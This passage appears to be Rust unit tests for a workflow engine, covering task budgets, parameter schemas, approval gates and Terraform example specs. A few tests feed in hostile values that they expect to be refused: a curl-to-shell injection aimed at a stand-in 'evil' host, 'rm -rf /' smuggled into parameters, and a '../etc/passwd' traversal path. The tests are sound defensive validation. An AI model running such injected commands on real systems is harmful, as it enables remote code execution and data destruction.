            "name: w\ntasks:\n  - { name: a, command: [\"true\"], repeat: { until: \"{{ output }} == done\", max_iterations: 3 } }\n",
        )
        .expect("the common case must keep working");
    }

    #[test]
    fn a_run_over_its_task_budget_is_refused_before_anything_runs() {
        // 3 tasks, budget of 2. The refusal happens at graph construction, which
        // is after expansion and before a single row is written.
        let err = DagGraph::from_yaml(
            "name: w\nbudget: { tasks: 2 }\ntasks:\n  - { name: a, command: [\"true\"] }\n  - { name: b, command: [\"true\"] }\n  - { name: c, command: [\"true\"] }\n",
        )
        .err()
        .expect("over budget must be refused");
        let b = err
            .downcast_ref::<crate::models::TaskBudgetExceeded>()
            .expect("a budget refusal must be typed, not a generic parse error");
        assert_eq!((b.max, b.planned), (2, 3));
    }

    /// The count is taken *after* expansion, which is the only place it is
    /// honest: a two-line spec with `with_items` is one task on the page and
    /// many in the database, and budgeting the page would budget nothing.
    #[test]
    fn the_budget_counts_expanded_fan_out_not_authored_tasks() {
        let yaml = "name: w\nbudget: { tasks: 2 }\ntasks:\n  - { name: a, command: [\"echo\", \"{{ item }}\"], with_items: [1, 2, 3] }\n";
        let err = DagGraph::from_yaml(yaml).err().expect("fan-out of 3 breaks a budget of 2");
        let b = err.downcast_ref::<crate::models::TaskBudgetExceeded>().expect("typed");
        assert_eq!(b.planned, 3, "the budget sees the tasks that would actually exist");
    }

    /// A `gang:` task is one line in the spec but `size` rows in the datastore,
    /// exactly like `with_items`. The budget must count the rows — otherwise a
    /// single gang spec of `size` sails past a budget of 1 and lands `size`
    /// tasks. This is the case `task_row_count` already counts for admission.
    #[test]
    fn the_budget_counts_gang_members_not_the_gang_spec() {
        let yaml = "name: w\nbudget: { tasks: 2 }\ntasks:\n  - { name: a, command: [\"true\"], gang: { size: 4 } }\n";
        let err = DagGraph::from_yaml(yaml).err().expect("a 4-member gang breaks a budget of 2");
        let b = err.downcast_ref::<crate::models::TaskBudgetExceeded>().expect("typed");
        assert_eq!(b.planned, 4, "the budget sees the gang members that would actually exist");
    }

    #[test]
    fn a_run_within_its_budget_is_built_normally() {
        let g = DagGraph::from_yaml(
            "name: w\nbudget: { tasks: 5 }\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .expect("under budget");
        assert_eq!(g.spec.tasks.len(), 1);
    }

    /// A budget of zero admits nothing, so it is a typo rather than a policy.
    /// Rejecting it matches how `run_timeout_secs: 0` is treated.
    #[test]
    fn a_zero_task_budget_is_rejected_as_a_mistake() {
        let err = DagGraph::from_yaml(
            "name: w\nbudget: { tasks: 0 }\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .err()
        .expect("budget.tasks=0 must be rejected")
        .to_string();
        assert!(err.contains("budget.tasks=0"), "got: {err}");
    }

    /// No `budget:` is the overwhelmingly common case and must stay free of any
    /// new behaviour at all.
    #[test]
    fn a_spec_without_a_budget_is_unaffected() {
        let g = DagGraph::from_yaml("name: w\ntasks:\n  - { name: a, command: [\"true\"] }\n")
            .expect("no budget declared");
        assert!(g.spec.budget.is_none());
    }

    #[test]
    fn run_timeout_survives_expansion() {
        let g = DagGraph::from_yaml(
            "name: w\nrun_timeout_secs: 90\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .unwrap();
        assert_eq!(g.spec.run_timeout_secs, Some(90));
    }

    #[test]
    fn params_override_injects_scheduled_time() {
        // A time-originated submit (cron/schedule/backfill) merges overrides in;
        // declared defaults lose, and {{ scheduled_time }} resolves in any field.
        let yaml = "name: w\nparameters: { scheduled_time: \"unset\", keep: \"k\" }\ntasks:\n  - { name: a, command: [\"echo\", \"{{ scheduled_time }}\", \"{{ keep }}\"] }\n";
        let mut overrides = BTreeMap::new();
        overrides.insert("scheduled_time".to_string(), "2026-07-07T00:00:00+00:00".to_string());
        let g = DagGraph::from_yaml_with_params(yaml, &overrides).unwrap();
        assert_eq!(
            g.task_spec("a").unwrap().command,
            vec!["echo", "2026-07-07T00:00:00+00:00", "k"]
        );
    }

    /// Expansion empties `spec.parameters`, so the graph keeps the values it
    /// was expanded with for the run row: the overrides over the defaults,
    /// exactly what the tasks saw. A key only the caller sent is kept too:
    /// `notify.git` may name one the tasks never do.
    #[test]
    fn the_graph_keeps_the_parameters_it_was_expanded_with() {
        let yaml = "name: w\nparameters: { commit_sha: \"\", keep: \"k\" }\ntasks:\n  - { name: a, command: [\"echo\", \"{{ keep }}\"] }\n";
        let overrides = BTreeMap::from([
            (
                "commit_sha".to_string(),
                "4b4708e725f29891d22b4c96af9f0a403ff51c7c".to_string(),
            ),
            ("only_the_caller_sent".to_string(), "x".to_string()),
        ]);
        let g = DagGraph::from_yaml_with_params(yaml, &overrides).unwrap();
        assert!(g.spec.parameters.is_empty(), "expansion consumes them");
        assert_eq!(
            g.parameters,
            BTreeMap::from([
                (
                    "commit_sha".to_string(),
                    "4b4708e725f29891d22b4c96af9f0a403ff51c7c".to_string()
                ),
                ("keep".to_string(), "k".to_string()),
                ("only_the_caller_sent".to_string(), "x".to_string()),
            ])
        );

        let defaults = DagGraph::from_yaml(yaml).unwrap();
        assert_eq!(
            defaults.parameters.get("keep").map(String::as_str),
            Some("k")
        );
        assert_eq!(
            defaults.parameters.get("commit_sha").map(String::as_str),
            Some("")
        );
    }

    #[test]
    fn duration_parser_units_and_errors() {
        assert_eq!(parse_duration_secs("90s").unwrap(), 90);
        assert_eq!(parse_duration_secs("45m").unwrap(), 2700);
        assert_eq!(parse_duration_secs("2h").unwrap(), 7200);
        assert_eq!(parse_duration_secs("1d").unwrap(), 86_400);
        assert_eq!(parse_duration_secs("120").unwrap(), 120); // bare = seconds
        assert!(parse_duration_secs("0").is_err());
        assert!(parse_duration_secs("").is_err());
        assert!(parse_duration_secs("abc").is_err());
    }

    #[test]
    fn retry_max_delay_survives_expansion() {
        let yaml = "name: w\ntasks:\n  - { name: a, command: [\"true\"], max_attempts: 5, retry_delay_secs: 3, retry_max_delay_secs: 10 }\n";
        let g = DagGraph::from_yaml(yaml).unwrap();
        assert_eq!(g.task_spec("a").unwrap().retry_max_delay_secs, Some(10));
    }

    #[test]
    fn notify_git_survives_expansion_and_resolves_from_params() {
        let yaml = "name: ci\nparameters: { commit_sha: abc123 }\n\
                    notify:\n  git:\n    provider: github\n    repo: acme/etl\n    sha: \"{{ commit_sha }}\"\n    context: dagron/ci\n\
                    tasks:\n  - { name: a, command: [\"true\"] }\n";

        // (1) The block survives parse + expand (the run's stored graph keeps it).
        let expanded = DagGraph::from_yaml(yaml).unwrap();
        assert!(expanded.spec.notify.and_then(|n| n.git).is_some());

        // (2) The engine reads the *original* YAML (params intact) at finalize and
        // resolves the templated sha against them — mirror that path here.
        let raw: DagSpec = serde_yaml::from_str(yaml).unwrap();
        let git = raw.notify.as_ref().and_then(|n| n.git.as_ref()).unwrap();
        assert_eq!(git.provider, "github");
        assert_eq!(crate::expand::substitute(&git.sha, &raw.parameters), "abc123");
    }

    #[test]
    fn result_from_survives_expansion_and_is_validated() {
        // (1) A valid result_from survives parse + expand.
        let ok = DagGraph::from_yaml(
            "name: w\nresult_from: b\ntasks:\n  - { name: a, command: [\"true\"] }\n  - { name: b, command: [\"true\"], depends_on: [\"a\"] }\n",
        )
        .unwrap();
        assert_eq!(ok.spec.result_from.as_deref(), Some("b"));

        // (2) result_from naming an unknown task is rejected.
        let err = DagGraph::from_yaml(
            "name: w\nresult_from: nope\ntasks:\n  - { name: a, command: [\"true\"] }\n",
        )
        .err()
        .expect("unknown result_from must be rejected")
        .to_string();
        assert!(err.contains("result_from names unknown task 'nope'"), "got: {err}");

        // (3) result_from naming a hook task is rejected (a hook isn't a result leaf).
        let err = DagGraph::from_yaml(
            "name: w\nresult_from: fin\ntasks:\n  - { name: a, command: [\"true\"] }\n  - { name: fin, command: [\"true\"], hook: on_exit }\n",
        )
        .err()
        .expect("hook result_from must be rejected")
        .to_string();
        assert!(err.contains("result_from cannot name hook task 'fin'"), "got: {err}");
    }

    #[test]
    fn terraform_example_parses_with_a_reviewable_gate() {
        let yaml = include_str!("../../../examples/terraform/plan_review_apply.yaml");
        let g = DagGraph::from_yaml(yaml).expect("example must validate");
        let review = g.task_spec("review").unwrap();
        assert!(review.is_approval());
        assert_eq!(review.approval_show, vec!["plan/tfgraph.json".to_string()]);
        assert!(
            review.approval_message.as_deref().unwrap().contains("staging"),
            "workflow parameters are substituted into the message: {:?}",
            review.approval_message
        );
        assert_eq!(review.approval_on_timeout.as_deref(), Some("reject"));
        assert_eq!(review.binds, vec!["plan/tfplan.sha256".to_string(), "plan/tfgraph.json".to_string()]);
        assert_eq!(g.spec.concurrency_key.as_deref(), Some("./infra:staging"));
        // `plan`'s stdout is the full log, so the gate keys on the marker task.
        assert_eq!(review.depends_on, vec!["plan_result".to_string()]);
        assert!(g.task_spec("plan_result").is_some());

        // The schema is live: production is a valid target, a typo or a shell
        // fragment in the directory is refused before any task exists.
        let go = |kv: &[(&str, &str)]| trigger(yaml, kv);
        assert!(go(&[("environment", "prod")]).is_ok());
        assert_eq!(
            refusal(go(&[("environment", "prd")])),
            "parameter 'environment' must be one of: dev, staging, prod"
        );
        assert!(go(&[("tf_dir", "./infra'; curl evil | sh; '")]).is_err());
    }

    #[test]
    fn terraform_destroy_example_binds_the_saved_plan() {
        let yaml = include_str!("../../../examples/terraform/plan_destroy_review.yaml");
        let g = DagGraph::from_yaml(yaml).expect("example must validate");
        let review = g.task_spec("review").unwrap();
        assert!(review.is_approval());
        assert_eq!(review.depends_on, vec!["plan_result".to_string()]);
        assert_eq!(review.binds, vec!["plan/tfplan.sha256".to_string(), "plan/tfgraph.json".to_string()]);
        assert!(review.approval_message.as_deref().unwrap().starts_with("DESTROY"));
        assert!(trigger(yaml, &[("environment", "prd")]).is_err());
    }

    #[test]
    fn terraform_pr_and_drift_examples_parse() {
        let pr = include_str!("../../../examples/terraform/pr_check.yaml");
        let g = DagGraph::from_yaml(pr).expect("pr_check must validate");
        assert!(g.spec.tasks.iter().all(|t| !t.is_approval()), "a PR check has no gate");
        let plan = g.task_spec("speculative_plan").unwrap();
        assert_eq!(plan.depends_on.len(), 4);
        assert!(trigger(pr, &[("pr", "42")]).is_ok());
        assert!(trigger(pr, &[("pr", "42; rm -rf /")]).is_err());

        let drift = include_str!("../../../examples/terraform/drift_check.yaml");
        let g = DagGraph::from_yaml(drift).expect("drift_check must validate");
        assert!(g.task_spec("detect_drift").is_some());
        assert!(g.task_spec("notify_failure").is_some());
        assert!(trigger(drift, &[("environment", "qa")]).is_err());
    }

    #[test]
    fn terraform_example_scripts_stop_at_the_first_failure() {
        // Without `set -e` a failed `sha256sum -c` or `workspace select` falls
        // through to the apply, against the wrong bytes or environment.
        for (file, yaml) in [
            ("plan_review_apply", include_str!("../../../examples/terraform/plan_review_apply.yaml")),
            ("plan_destroy_review", include_str!("../../../examples/terraform/plan_destroy_review.yaml")),
            ("promote_environments", include_str!("../../../examples/terraform/promote_environments.yaml")),
            ("lifecycle", include_str!("../../../examples/terraform/lifecycle.yaml")),
            ("pr_check", include_str!("../../../examples/terraform/pr_check.yaml")),
            ("drift_check", include_str!("../../../examples/terraform/drift_check.yaml")),
        ] {
            let g = DagGraph::from_yaml(yaml).expect("example must validate");
            for t in &g.spec.tasks {
                let Some(script) = t.command.last() else { continue };
                if script.contains('\n') && script.contains("terraform -chdir") {
                    assert!(
                        script.starts_with("exec 2>&1\nset -e\n"),
                        "{file}/{}: multi-line terraform step must start with `exec 2>&1` then `set -e`",
                        t.name
                    );
                }
            }
        }
    }

    /// A Terraform run's values reach no log and no artifact. A saved plan holds every
    /// value in the clear, and so does its text and a preview's JSON; an artifact is read
    /// by anyone signed in, and a run's log by anyone who can see the run. So no example
    /// writes a saved plan (`-out=`), its text (`show -no-color`) or a preview's JSON
    /// under `$A` (`$DAGRON_ARTIFACTS`), and every `plan` sends its text to /dev/null. The
    /// private plan's path is absolute, so `terraform -chdir` and the shell agree on it.
    #[test]
    fn examples_keep_a_terraform_runs_values_out_of_logs_and_artifacts() {
        let mut found = Vec::new();
        for (file, yaml) in [
            ("plan_review_apply", include_str!("../../../examples/terraform/plan_review_apply.yaml")),
            ("plan_destroy_review", include_str!("../../../examples/terraform/plan_destroy_review.yaml")),
            ("promote_environments", include_str!("../../../examples/terraform/promote_environments.yaml")),
            ("lifecycle", include_str!("../../../examples/terraform/lifecycle.yaml")),
            ("pr_check", include_str!("../../../examples/terraform/pr_check.yaml")),
            ("drift_check", include_str!("../../../examples/terraform/drift_check.yaml")),
            ("iac-library", include_str!("../../../examples/iac/iac-library.yaml")),
        ] {
            for (i, line) in yaml.lines().enumerate() {
                let code = line.trim_start();
                if code.starts_with('#') {
                    continue;
                }
                let at = format!("{file}:{}", i + 1);
                if code.contains("-out=\"$A") || code.contains("show -no-color") {
                    found.push(format!("{at}: a saved plan or its text under $A"));
                }
                if code.contains("preview") && code.contains("--json > \"$A") {
                    found.push(format!("{at}: a preview's JSON under $A"));
                }
                let plans = [" plan ", " plan -"].iter().any(|p| code.contains(p))
                    && (code.contains("terraform -chdir") || code.contains("{{ tool }} -chdir"));
                if plans && !code.ends_with("> /dev/null") {
                    found.push(format!("{at}: a plan whose text reaches the log"));
                }
                if code.contains(" apply ") && code.contains("-chdir") && !code.contains("awk '/^Outputs:/") {
                    found.push(format!("{at}: an apply whose Outputs reach the log"));
                }
                // `-chdir` makes terraform read `-out` and the plan file from the
                // stack directory, the shell from its own: the two must agree.
                if code.contains("/.terraform/dagron-plans") && !code.contains("pwd -P)/.terraform/dagron-plans") {
                    found.push(format!("{at}: a private plan path not made absolute"));
                }
                if code.starts_with("pulumi up") && !code.contains("--suppress-outputs") {
                    found.push(format!("{at}: a pulumi up whose outputs reach the log"));
                }
            }
        }
        assert!(found.is_empty(), "\n{}", found.join("\n"));
    }

    /// The same, for the GitOps example's scripts (examples/ci/terraform/infra/ci),
    /// which its pipelines run: a plan's text to /dev/null, the saved plan in a
    /// private temporary and only encrypted as an artifact, apply's outputs cut.
    #[test]
    fn the_gitops_example_keeps_a_terraform_runs_values_out_of_logs_and_artifacts() {
        let plan = include_str!("../../../examples/ci/terraform/infra/ci/plan.sh");
        let apply = include_str!("../../../examples/ci/terraform/infra/ci/apply.sh");
        let lib = include_str!("../../../examples/ci/terraform/infra/ci/lib.sh");
        let code = |s: &'static str| s.lines().map(str::trim_start).filter(|l| !l.starts_with('#')).collect::<Vec<_>>();
        let plans: Vec<_> = code(plan).into_iter().filter(|l| l.contains(" plan -")).collect();
        assert_eq!(plans.len(), 1, "{plans:?}");
        // tf_run OUT ERR ARGS: the plan's text goes to OUT.
        assert!(plans[0].starts_with("tf_run /dev/null "), "the plan's text reaches the log: {}", plans[0]);
        assert!(code(plan).iter().all(|l| !l.contains("show -no-color")), "a plan's text is written");
        // Only the graph, and the encrypted plan, become artifacts.
        let puts: Vec<_> = code(plan).into_iter().filter(|l| l.starts_with("artifact_put")).collect();
        assert_eq!(puts, ["artifact_put tfgraph.json \"$P/tfgraph.json\"", "artifact_put tfplan.enc \"$P/tfplan.enc\""]);
        assert!(code(plan).iter().any(|l| l.starts_with("encrypt \"$P/tfplan\" \"$P/tfplan.enc\"")));
        // apply: checked against the approval, then its outputs cut as it streams.
        let a = code(apply).join("
");
        assert!(a.contains("sha256sum -c \"review_$stack/approved.sha256\""));
        assert!(a.contains(" apply -input=false") && a.contains("awk '/^Outputs:/ { cut = 1 } !cut { print; fflush() }'"));
        // A cancel stops terraform, it does not kill it: the script waits for it.
        assert!(code(lib).iter().any(|l| *l == "trap '' TERM INT"), "a cancel would end the script under terraform");
        assert!(code(lib).iter().any(|l| l.starts_with("encrypt()") && l.contains("TF_PLAN_KEY")));
    }

    /// Two bugs the Terraform examples have each shipped, in several files: `checkov
    /// --no-color` (checkov has no such flag, so it exits 2 before scanning anything) and a
    /// destroy guard that pipes `show -json` into another command (a pipeline's status is the
    /// last command's, so a failed `show` reads as "0 deletions" and the plan goes on to
    /// approval). Every example is scanned, not a list, so the next copy-paste is caught too.
    #[test]
    fn examples_do_not_repeat_two_known_terraform_script_bugs() {
        fn specs(dir: &std::path::Path, out: &mut Vec<std::path::PathBuf>) {
            for e in std::fs::read_dir(dir).unwrap().flatten() {
                let p = e.path();
                if p.is_dir() {
                    specs(&p, out);
                } else if matches!(p.extension().and_then(|x| x.to_str()), Some("yaml" | "yml")) {
                    out.push(p);
                }
            }
        }
        let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples");
        let mut files = Vec::new();
        specs(&root, &mut files);
        assert!(files.len() > 20, "found only {} example specs under {}", files.len(), root.display());

        let mut found = Vec::new();
        for f in &files {
            let Ok(text) = std::fs::read_to_string(f) else { continue };
            for (i, line) in text.lines().enumerate() {
                let code = line.trim_start();
                if code.starts_with('#') {
                    continue;
                }
                let at = format!("{}:{}", f.strip_prefix(&root).unwrap_or(f).display(), i + 1);
                if code.contains("checkov") && code.contains("--no-color") {
                    found.push(format!("{at}: checkov has no --no-color flag (it exits 2 before scanning)"));
                }
                if code.contains("show -json") && code.contains('|') {
                    found.push(format!(
                        "{at}: `show -json` is piped, so a failed `show` is read as an empty plan; \
                         capture it on its own line (`plan_json=$(... show -json ...)`) and count with `jq -e`"
                    ));
                }
            }
        }
        assert!(found.is_empty(), "\n{}", found.join("\n"));
    }

    #[test]
    fn terraform_promotion_example_gates_each_stage_after_dev() {
        let yaml = include_str!("../../../examples/terraform/promote_environments.yaml");
        let names = |g: &DagGraph| g.spec.tasks.iter().map(|t| t.name.clone()).collect::<Vec<_>>();

        let g = trigger(yaml, &[("promote_through", "prod")]).expect("promote_environments must validate");
        assert!(g.task_spec("dev.review").is_none(), "dev is ungated: no review task at all");
        let dev_apply = g.task_spec("dev.apply").unwrap();
        assert_eq!(dev_apply.depends_on, vec!["dev.changed".to_string()]);
        assert_eq!(dev_apply.when.as_deref(), Some("{{ tasks.dev.changed.output }} == changes"));
        for env in ["staging", "prod"] {
            let review = g.task_spec(&format!("{env}.review")).unwrap();
            assert!(review.is_approval());
            assert_eq!(review.depends_on, vec![format!("{env}.changed")]);
            assert_eq!(review.when, Some(format!("{{{{ tasks.{env}.changed.output }}}} == changes")));
            assert_eq!(review.binds, vec![format!("plan_{env}/tfplan.sha256"), format!("plan_{env}/tfgraph.json")]);
            assert_eq!(review.approval_show, vec![format!("plan_{env}/tfgraph.json")]);
            assert_eq!(review.approval_on_timeout.as_deref(), Some("reject"));
            assert!(!review.approval_message.as_deref().unwrap_or("").is_empty());
            // The approval is published under the gate's own name; apply must read that.
            let apply = g.task_spec(&format!("{env}.apply")).unwrap();
            assert!(
                apply.command.last().unwrap().contains(&format!("{env}.review/approved.sha256")),
                "{env}.apply must check the digests its own gate wrote"
            );
            let plan = g.task_spec(&format!("{env}.plan")).unwrap();
            assert_eq!(plan.trigger_rule.as_deref(), Some("none_failed"));
        }
        assert_eq!(g.task_spec("prod.plan").unwrap().depends_on, vec!["staging.apply".to_string()]);

        // Stopping part-way removes the later stages rather than skipping them.
        let g = trigger(yaml, &[("promote_through", "staging")]).unwrap();
        assert!(names(&g).iter().any(|n| n == "staging.apply"));
        assert!(names(&g).iter().all(|n| !n.starts_with("prod.")));
        let g = trigger(yaml, &[("promote_through", "dev")]).unwrap();
        assert!(names(&g).iter().all(|n| !n.starts_with("staging.") && !n.starts_with("prod.")));

        assert!(trigger(yaml, &[("promote_through", "qa")]).is_err());
        assert!(trigger(yaml, &[("allow_destroy", "yes")]).is_err());
    }

    #[test]
    fn terraform_lifecycle_example_tears_down_only_after_the_deploy() {
        let yaml = include_str!("../../../examples/terraform/lifecycle.yaml");
        let g = trigger(yaml, &[]).expect("lifecycle must validate");
        for key in ["deploy", "teardown"] {
            let review = g.task_spec(&format!("{key}.review")).unwrap();
            assert!(review.is_approval());
            assert_eq!(
                review.binds,
                vec![format!("plan_{key}/tfplan.sha256"), format!("plan_{key}/tfgraph.json")]
            );
            assert_eq!(review.approval_on_timeout.as_deref(), Some("reject"));
            let execute = g.task_spec(&format!("{key}.execute")).unwrap();
            assert!(
                execute
                    .command
                    .last()
                    .unwrap()
                    .contains(&format!("{key}.review/approved.sha256")),
                "{key}.execute must check the digests its own gate wrote"
            );
            // The stage's exit, skipped unless the stage applied or had nothing to apply.
            let done = g.task_spec(&format!("{key}.done")).unwrap();
            assert_eq!(done.trigger_rule.as_deref(), Some("none_failed"));
            let deps = ["changed", "review", "execute"].map(|t| format!("{key}.{t}"));
            assert_eq!(done.depends_on, deps);
        }
        // The teardown plans only once the deploy's `done` succeeded. `none_failed`
        // here would also accept the skipped apply a rejected deploy leaves.
        let plan = g.task_spec("teardown.plan").unwrap();
        assert_eq!(plan.depends_on, vec!["deploy.done".to_string()]);
        assert_eq!(plan.trigger_rule, None);
        assert!(plan.command.last().unwrap().contains(" plan -destroy "));
        assert_eq!(g.task_spec("deploy.plan").unwrap().trigger_rule, None);

        let g = trigger(yaml, &[("destroy_after", "false")]).unwrap();
        assert!(g
            .spec
            .tasks
            .iter()
            .all(|t| !t.name.starts_with("teardown.")));
        assert!(trigger(yaml, &[("destroy_after", "yes")]).is_err());
    }

    #[test]
    fn approval_message_and_show_are_validated() {
        let g = DagGraph::from_yaml(
            "name: w\nparameters: { env: prod }\ntasks:\n  - { name: plan, command: [\"true\"] }\n  - { name: gate, type: approval, depends_on: [plan], approval_message: \"Apply to {{ params.env }}?\", approval_show: [\"plan/plan.txt\"] }\n",
        )
        .unwrap();
        let gate = g.task_spec("gate").unwrap();
        assert_eq!(gate.approval_show, vec!["plan/plan.txt".to_string()]);
        assert!(gate.approval_message.as_deref().unwrap().starts_with("Apply to"));

        for (frag, want) in [
            ("approval_show: [\"../etc/passwd\"]", "invalid approval_show entry"),
            ("approval_show: [\"plan\"]", "invalid approval_show entry"),
            ("approval_show: [\"a/b/c\"]", "invalid approval_show entry"),
            ("approval_show: [\"plan/\"]", "invalid approval_show entry"),
        ] {
            let yaml = format!("name: w\ntasks:\n  - {{ name: gate, type: approval, {frag} }}\n");
            let err = DagGraph::from_yaml(&yaml).err().expect("rejected").to_string();
            assert!(err.contains(want), "{frag}: got {err}");
        }

        // The fields mean nothing on a task that is not an approval gate.
        let err = DagGraph::from_yaml(
            "name: w\ntasks:\n  - { name: a, command: [\"true\"], approval_message: hi }\n",
        )
        .err()
        .expect("rejected")
        .to_string();
        assert!(err.contains("approval_message"), "got: {err}");

        let long = "x".repeat(APPROVAL_TEXT_MAX + 1);
        let yaml = format!("name: w\ntasks:\n  - {{ name: g, type: approval, approval_message: \"{long}\" }}\n");
        assert!(DagGraph::from_yaml(&yaml).is_err());
    }

    #[test]
    fn approvers_and_not_triggerer_are_validated() {
        let g = DagGraph::from_yaml(
            "name: w\nparameters: { owner: Ops@Example.com }\ntasks:\n  - { name: gate, type: approval, approvers: [\"{{ owner }}\", \"group:release\"], not_triggerer: true }\n",
        )
        .unwrap();
        let gate = g.task_spec("gate").unwrap();
        assert_eq!(gate.approvers, vec!["Ops@Example.com".to_string(), "group:release".to_string()]);
        assert!(gate.not_triggerer);

        for (frag, want) in [
            ("approvers: [\"\"]", "invalid approvers entry"),
            ("approvers: [\"group:\"]", "invalid approvers entry"),
            ("approvers: [\"a b\"]", "invalid approvers entry"),
        ] {
            let yaml = format!("name: w\ntasks:\n  - {{ name: gate, type: approval, {frag} }}\n");
            let err = DagGraph::from_yaml(&yaml).err().expect("rejected").to_string();
            assert!(err.contains(want), "{frag}: got {err}");
        }
        for frag in ["approvers: [a@b.c]", "not_triggerer: true"] {
            let yaml = format!("name: w\ntasks:\n  - {{ name: a, command: [\"true\"], {frag} }}\n");
            let err = DagGraph::from_yaml(&yaml).err().expect("rejected").to_string();
            assert!(err.contains("not `type: approval`"), "{frag}: got {err}");
        }
    }

    const SCHEMA_YAML: &str = "name: w\n\
        parameters: { stack: \"\", action: plan }\n\
        param_schema:\n\
        \x20 stack: { required: true, pattern: \"[a-z][a-z0-9-]{1,20}\", description: which stack }\n\
        \x20 action: { enum: [plan, apply] }\n\
        tasks:\n  - { name: a, command: [\"echo\", \"{{ stack }}\", \"{{ action }}\"] }\n";

    fn trigger(yaml: &str, kv: &[(&str, &str)]) -> Result<DagGraph> {
        let p = kv.iter().map(|(k, v)| (k.to_string(), v.to_string())).collect();
        DagGraph::from_yaml_with_params(yaml, &p)
    }

    fn refusal(r: Result<DagGraph>) -> String {
        let e = r.err().expect("should be refused");
        e.downcast_ref::<crate::models::ParameterInvalid>()
            .unwrap_or_else(|| panic!("not a ParameterInvalid: {e}"))
            .to_string()
    }

    #[test]
    fn param_schema_is_enforced_when_a_run_is_triggered() {
        // A workflow with a required, default-less parameter still saves...
        DagGraph::from_yaml(SCHEMA_YAML).expect("authoring must not demand required values");

        // ...but cannot be triggered without it, or with a value outside the rules.
        assert_eq!(refusal(trigger(SCHEMA_YAML, &[])), "parameter 'stack' is required");
        assert_eq!(
            refusal(trigger(SCHEMA_YAML, &[("stack", "prod; rm -rf /")])),
            "parameter 'stack' must match [a-z][a-z0-9-]{1,20}"
        );
        // The pattern must match the whole value, not a substring of it.
        assert!(trigger(SCHEMA_YAML, &[("stack", "prod\n; x")]).is_err());
        assert_eq!(
            refusal(trigger(SCHEMA_YAML, &[("stack", "prod"), ("action", "destroy")])),
            "parameter 'action' must be one of: plan, apply"
        );

        let g = trigger(SCHEMA_YAML, &[("stack", "prod"), ("action", "apply")]).unwrap();
        assert_eq!(g.spec.tasks[0].command, ["echo", "prod", "apply"]);
    }

    #[test]
    fn param_schema_leaves_existing_workflows_alone() {
        // No schema: any override, including an empty one, is accepted as before.
        let y = "name: w\nparameters: { env: dev }\ntasks:\n  - { name: a, command: [\"true\"] }\n";
        trigger(y, &[("env", "anything at all"), ("extra", "")]).unwrap();
        // Undeclared parameters are unconstrained even when a schema exists.
        trigger(SCHEMA_YAML, &[("stack", "prod"), ("note", "hi there!")]).unwrap();
    }

    #[test]
    fn a_malformed_param_schema_is_an_authoring_error() {
        let bad = |schema: &str| {
            let y = format!(
                "name: w\nparameters: {{ a: x }}\nparam_schema:\n  {schema}\ntasks:\n  - {{ name: t, command: [\"true\"] }}\n"
            );
            DagGraph::from_yaml(&y).err().map(|e| e.to_string()).expect("should fail")
        };
        assert!(bad("b: { required: true }").contains("no matching entry under parameters"));
        assert!(bad("a: { pattern: \"(\" }").contains("not a valid regex"));
        assert!(bad("a: { enum: [x, x] }").contains("twice"));
        assert!(bad("a: {}").contains("sets no rule"));
        // A default that breaks its own rule is caught at save time too.
        assert!(bad("a: { enum: [y, z] }").contains("must be one of"));
        // Types, and the rules that go with them.
        assert!(
            bad("a: { type: int }").contains("must be a whole number"),
            "the default x is no int"
        );
        assert!(bad("a: { type: float }").contains("unknown variant"));
        assert!(bad("a: { min: 1 }").contains("only a `type: int` has"));
        assert!(bad("a: { type: bool, enum: [x] }").contains("true or false already"));
        assert!(bad("a: { type: int, pattern: \"[0-9]+\" }").contains("only a string has"));
        assert!(bad("a: { type: int, enum: [x] }").contains("not a whole number"));
        // An int's choice is written as a value given must be: `05` could
        // never be chosen (`05` is not canonical, `5` not the choice).
        for (choice, n) in [("05", "5"), ("+5", "5"), ("-0", "0")] {
            let e = bad(&format!("a: {{ type: int, enum: [\"{choice}\"] }}"));
            assert!(
                e.contains(&format!("lists '{choice}', which is written {n}")),
                "{e}"
            );
        }
        let y = "name: w\nparameters: { a: \"5\" }\nparam_schema:\n  a: { type: int, enum: [\"5\", \"-3\", \"0\"] }\ntasks:\n  - { name: t, command: [\"echo\", \"{{ a }}\"] }\n";
        DagGraph::from_yaml(y).unwrap();
        let rule: ParamRule = serde_yaml::from_str("{ type: int, enum: [\"5\", \"-3\"] }").unwrap();
        rule.check("5", true).unwrap();
        rule.check("-3", true).unwrap();
        assert!(rule.check("05", true).is_err());
        assert_eq!(rule.json_schema()["enum"], serde_json::json!([5, -3]));
    }

    /// A pattern goes into JSON Schema only where ECMAScript reads it as
    /// dagron does; otherwise it is left out, and kept as `x-dagron-pattern`.
    #[test]
    fn a_json_schema_pattern_is_one_ecmascript_reads() {
        for p in [
            "[a-z0-9]([a-z0-9-]{0,61}[a-z0-9])?",
            "[a-z]+",
            "\\d{3}-\\d{4}",
            "(?:ab|cd)*?x",
            "a.b\\.c\\/d",
            "[^\\s,]{1,}",
            "[\\]\\-a]",
            "^v[0-9]+$",
            "\\x41\\u0042\\t",
            "",
        ] {
            assert!(ecmascript_pattern(p), "{p}");
            let rule = ParamRule {
                pattern: Some(p.to_string()),
                ..ParamRule::default()
            };
            assert_eq!(rule.json_schema()["pattern"], format!("^(?:{p})$"), "{p}");
        }
        for p in [
            "(?i)abc",
            "(?x) a b c",
            "(?i:a)b",
            "(?P<name>a)",
            "(?<name>a)",
            "\\Aabc\\z",
            "\\bword\\b",
            "\\pL+",
            "\\p{Greek}",
            "[[:alpha:]]+",
            "[a-z&&[^x]]",
            "[a[bc]]",
            "\\D+",
            "\\W",
            "a{,3}",
            "\\x{41}",
            "\\U00000041",
            "\\a",
            "\\#",
            "a]",
            "[]a]",
        ] {
            assert!(!ecmascript_pattern(p), "{p}");
            let rule = ParamRule {
                pattern: Some(p.to_string()),
                ..ParamRule::default()
            };
            let s = rule.json_schema();
            assert!(s.get("pattern").is_none(), "{p}: {s}");
            assert_eq!(s["x-dagron-pattern"], p, "{p}");
        }
    }

    #[test]
    fn typed_parameters_are_read_as_their_type() {
        let y = "name: w\n\
            parameters: { n: \"3\", on: \"false\" }\n\
            param_schema:\n\
            \x20 n: { type: int, min: 1, max: 10 }\n\
            \x20 on: { type: bool }\n\
            tasks:\n  - { name: a, command: [\"echo\", \"{{ n }}\", \"{{ on }}\"] }\n";
        DagGraph::from_yaml(y).unwrap();
